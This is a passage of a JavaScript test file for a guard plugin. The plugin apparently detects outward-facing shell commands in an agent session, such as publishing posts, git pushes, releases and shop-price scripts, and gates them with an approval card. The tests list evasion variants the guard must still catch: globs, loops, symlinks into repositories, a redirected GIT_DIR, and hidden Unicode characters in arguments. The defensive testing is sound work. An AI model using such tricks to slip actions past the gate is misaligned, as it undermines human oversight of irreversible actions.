    [`cd ${ws} && sleep 90 && bash tools/publish.sh "待发/02-三分钟早餐.md"; echo "---exit code: $?"`, ws],
    ['sleep 90; bash tools/publish.sh "待发/02-三分钟早餐.md" 2>&1; echo "---exit code: $?"', ws],
    [`bash ${ws}/tools/publish.sh ${ws}/待发/02-三分钟早餐.md`, ws],
    ["cd 待发 && bash ../tools/publish.sh 02-三分钟早餐.md", ws],
  ]) {
    const found = infos(command, cwd);
    assert.deepEqual(found.map((one) => [one.kind, one.key, one.unknown]), [["publish", key, undefined]], command);
    assert.equal(found[0].command, command, "the card shows the whole command");
  }
  assert.deepEqual(infos("bash tools/publish.sh 待发/01.md").map((one) => [one.script, one.refs]), [["publish.sh", ["待发/01.md"]]]);
  assert.deepEqual(infos("bash tools/publish.sh a.md b.md c.md")[0].refs, ["a.md", "b.md", "c.md"], "every piece it is given");
  assert.deepEqual(infos("bash -n tools/publish.sh && echo ok"), [], "a syntax check sends nothing");
  assert.equal(infos('for f in 待发/*.md; do bash tools/publish.sh "$f"; done')[0].unknown, true, "a loop's variable: a piece it cannot tell");
  assert.equal(infos("bash tools/publish.sh 待发/*.md")[0].unknown, true, "a glob too");
  // Lab 12-17: a body over several lines is the body's own text, read like any other; a hidden character is not.
  const lines = infos("bash tools/publish.sh 会员群 '周年庆\n\n时间：12 月 21 日\t10:00'")[0];
  assert.deepEqual([lines.refs, lines.unknown], [["会员群", "周年庆\n\n时间：12 月 21 日\t10:00"], undefined]);
  for (const hidden of ["\u200b", "\u202e", "\u0007", "\r"]) assert.equal(infos(`bash tools/publish.sh '会员${hidden}群'`)[0].unknown, true, JSON.stringify(hidden));
});

test("§11 bottom line: a release or a push in a git repository is judged exactly as before; anything not sure to be outside git stays a release", async () => {
  const { outwardOf, outwardInfo, gitFacts } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { ws, repo } = await publishBench();
  const infos = async (command, cwd) => {
    const out = [];
    for (const hit of outwardOf(bash(command), { cwd, home: HOME, windows: false })) out.push(outwardInfo(hit, typeof hit.dir === "string" && typeof hit.publish !== "string" ? await gitFacts(hit.dir, hit.remote) : {}));
    return out.map((one) => [one.kind, one.key, one.unknown === true]);
  };
  // In the repository: as on main (a release script by name, publish.sh too; git push, tag, npm publish, gh release).
  assert.deepEqual(await infos("bash scripts/release.sh 0.1.72", repo), [["release", `release|${repo}|the release script release.sh|0.1.72`, false]]);
  assert.deepEqual(await infos("bash scripts/publish.sh 0.1.72", repo), [["release", `release|${repo}|the release script publish.sh|0.1.72`, false]]);
  assert.deepEqual(await infos("git push origin main", repo), [["push", `push|${repo}|origin|main`, false]]);
  assert.deepEqual(await infos("git tag v1", repo), [["tag", `tag|${repo}||v1`, false]]);
  assert.deepEqual((await infos("npm publish", repo)).map((one) => one[0]), ["release"]);
  assert.deepEqual((await infos("gh release create v1", repo)).map((one) => one[0]), ["release"]);
  assert.deepEqual(await infos(`cd ${repo} && bash scripts/release.sh 1.0; echo $?`, ws), [["release", "release||the release script release.sh|1.0", true]], "a cd into a repository, the folder not trusted: as before (unknown)");
  // Any one of the three folders in a repository, or not told: a release.
  assert.deepEqual((await infos(`bash ${repo}/scripts/publish.sh a.md`, ws)).map((one) => one[0]), ["release"], "the script lives in a repository");
  assert.deepEqual((await infos(`bash ${ws}/tools/publish.sh a.md`, repo)).map((one) => one[0]), ["release"], "the Session works in a repository");
  assert.deepEqual((await infos('cd "$X" && bash tools/publish.sh a.md', ws)).map((one) => one[0]), ["release"], "a folder it cannot tell");
  assert.deepEqual((await infos("GIT_DIR=/x/.git bash tools/publish.sh a.md", ws)).map((one) => one[0]), ["release"], "git pointed elsewhere");
  assert.deepEqual((await infos("bash tools/nothere-publish.sh a.md", ws)).map((one) => one[0]), ["release"], "no such script file");
});

test("§11 second review 1 / 4: objects are the pieces (files resolved, option values left out); naming no piece is a piece it cannot tell", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { ws } = await publishBench();
  const info = (command) => outwardInfo(outwardOf(bash(command), { cwd: ws, home: HOME, windows: false })[0], {});
  assert.deepEqual(info("bash tools/publish.sh 待发/01.md 待发/02.md").objects, [`${ws}/待发/01.md`, `${ws}/待发/02.md`]);
  assert.deepEqual(info("bash tools/publish.sh --platform xhs 待发/01.md").objects, [`${ws}/待发/01.md`], "--platform xhs is not a piece");
  assert.equal(info("bash tools/publish.sh --platform xhs 待发/01.md").key, info("bash tools/publish.sh 待发/01.md").key);
  assert.deepEqual(info("bash tools/publish.sh --platform xhs --title 三分钟早餐").objects, ["三分钟早餐"], "a title by its option");
  assert.deepEqual(info("bash tools/publish.sh 三分钟早餐").objects, ["三分钟早餐"]);
  for (const command of ["bash tools/publish.sh", "cat 待发/01.md | bash tools/publish.sh -", "bash tools/publish.sh --all", "bash tools/publish.sh --platform xhs"]) {
    assert.equal(info(command).unknown, true, command);
  }
  // Third review: an option's value that looks like a file is not a piece (--config c.yaml, --platform xhs.com);
  // a piece named by its option is (--file).
  assert.deepEqual(info('bash tools/publish.sh "My Post" --platform xhs.com').objects, ["My Post"]);
  assert.deepEqual(info("bash tools/publish.sh 待发/01.md --config c.yaml").objects, [`${ws}/待发/01.md`]);
  assert.notDeepEqual(info("bash tools/publish.sh 待发/01.md --config c.yaml").objects, info("bash tools/publish.sh 待发/02.md --config c.yaml").objects, "a shared config is not the same piece");
  assert.deepEqual(info("bash tools/publish.sh --file 待发/02.md").objects, [`${ws}/待发/02.md`]);
  // Fourth review: a post behind an option that does not name one makes the command one it cannot tell.
  for (const command of ["bash tools/publish.sh --dry-run 待发/01.md 待发/02.md", "bash tools/publish.sh -f 待发/01.md xhs", "bash tools/publish.sh --input 待发/01.md 待发/02.md", "bash tools/publish.sh 待发/01.md --config c.yaml"]) {
    assert.equal(info(command).unknown, true, command);
  }
});

test("§11 second review 3: a folder or a script linked into a repository is in the repository: a release, as before", async () => {
  const { outwardOf, inGitRepo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { symlinkSync, writeFileSync } = await import("node:fs");
  const { root, ws, repo } = await publishBench();
  writeFileSync(join(repo, "scripts", "post-publish.sh"), "#!/usr/bin/env bash\n");
  const linked = join(root, "linktools");
  symlinkSync(join(repo, "scripts"), linked);
  assert.equal(inGitRepo(linked), true, "the real path is in the repository");
  const kinds = (command, cwd) => outwardOf(bash(command), { cwd, home: HOME, windows: false }).map((hit) => (typeof hit.publish === "string" ? "publish" : hit.kind));
  assert.deepEqual(kinds("bash release.sh 1.0", linked), ["release"], "cwd a link into the repository");
  symlinkSync(join(repo, "scripts", "post-publish.sh"), join(ws, "tools", "link-publish.sh"));
  assert.deepEqual(kinds("bash tools/link-publish.sh 待发/01.md", ws), ["release"], "the script is a link into the repository");
  assert.deepEqual(kinds("bash tools/publish.sh 待发/01.md", ws), ["publish"], "the plain one still is content");
});

// 规则包规格 §12（12-10）：规则包的撤不回清单——脚本名里有包给的词，也按发版脚本认，带上包的说法；只会多拦。
test("§12: a script a rule pack names is gated like a publish script, with the pack's label; without the list nothing changes", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { writeFileSync } = await import("node:fs");
  const { ws, repo } = await publishBench();
  writeFileSync(join(ws, "tools", "set-budget.sh"), "#!/usr/bin/env bash\n");
  writeFileSync(join(ws, "tools", "改价.sh"), "#!/usr/bin/env bash\n");
  writeFileSync(join(repo, "scripts", "set-budget.sh"), "#!/usr/bin/env bash\n");
  const scripts = [{ word: "set-budget", label: "改店铺后台" }, { word: "改价", label: "改店铺后台" }];
  const infos = (command, cwd = ws, list = scripts) => outwardOf(bash(command), { cwd, home: HOME, windows: false, scripts: list }).map((hit) => outwardInfo(hit, {}));
  const one = infos("bash tools/set-budget.sh C 500");
  assert.deepEqual(one.map((info) => [info.kind, info.label, info.refs]), [["publish", "改店铺后台", ["C", "500"]]]);
  assert.deepEqual(infos(`${ws}/tools/set-budget.sh A 150`).map((info) => [info.kind, info.label]), [["publish", "改店铺后台"]], "run directly");
  assert.deepEqual(infos("bash tools/改价.sh 灵越 5199").map((info) => info.label), ["改店铺后台"], "a Chinese word");
  // 找不到的脚本：放在不存在的目录里（Mac 的文件系统不分大小写，SET-BUDGET.sh 会找到 set-budget.sh）
  assert.deepEqual(infos("bash missing/set-budget.sh C 500").map((info) => [info.kind, info.label]), [["release", "改店铺后台"]], "a script it cannot find: a release (a card), as publish.sh would be");
  assert.deepEqual(infos("bash tools/set-budget.sh C 500", ws, []), [], "without a pack: not gated, as before");
  assert.deepEqual(infos("bash tools/get-budget.sh C", ws), [], "a word it does not contain: not gated");
  // In a git repository: a release (as a release script is), with the label.
  const inRepo = infos("bash scripts/set-budget.sh C 500", repo);
  assert.equal(inRepo[0].kind, "release");
  assert.equal(inRepo[0].label, "改店铺后台");
  // publish.sh stays what it was: its own kind, no pack label.
  assert.equal(infos("bash tools/publish.sh 待发/01.md")[0].label, undefined);
});

test("§12 review: pack words match whole words of the script's name, never its extension or the middle of a word; bun run stays a package release", async () => {
  const { outwardOf, outwardInfo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { writeFileSync } = await import("node:fs");
  const { ws } = await publishBench();
  for (const name of ["build.js", "reset_cache.py", "display.js", "set-budget.sh"]) writeFileSync(join(ws, "tools", name), "#!/usr/bin/env bash\n");
  const scripts = [{ word: "js", label: "x" }, { word: "set", label: "x" }, { word: "play", label: "x" }];
  const kinds = (command) => outwardOf(bash(command), { cwd: ws, home: HOME, windows: false, scripts }).map((hit) => outwardInfo(hit, {}).kind);
  assert.deepEqual(kinds("node tools/build.js"), []);
  assert.deepEqual(kinds("python3 tools/reset_cache.py"), []);
  assert.deepEqual(kinds("node tools/display.js"), []);
  assert.deepEqual(kinds("bash tools/set-budget.sh C 1"), ["publish"], "set as a whole word");
  const bunHits = outwardOf(bash("bun run deploy ./set-budget.ts"), { cwd: ws, home: HOME, windows: false, scripts: [{ word: "set-budget", label: "x" }] });
  assert.deepEqual(bunHits.map((hit) => [hit.what, hit.pack]), [["bun run deploy", undefined]]);
});
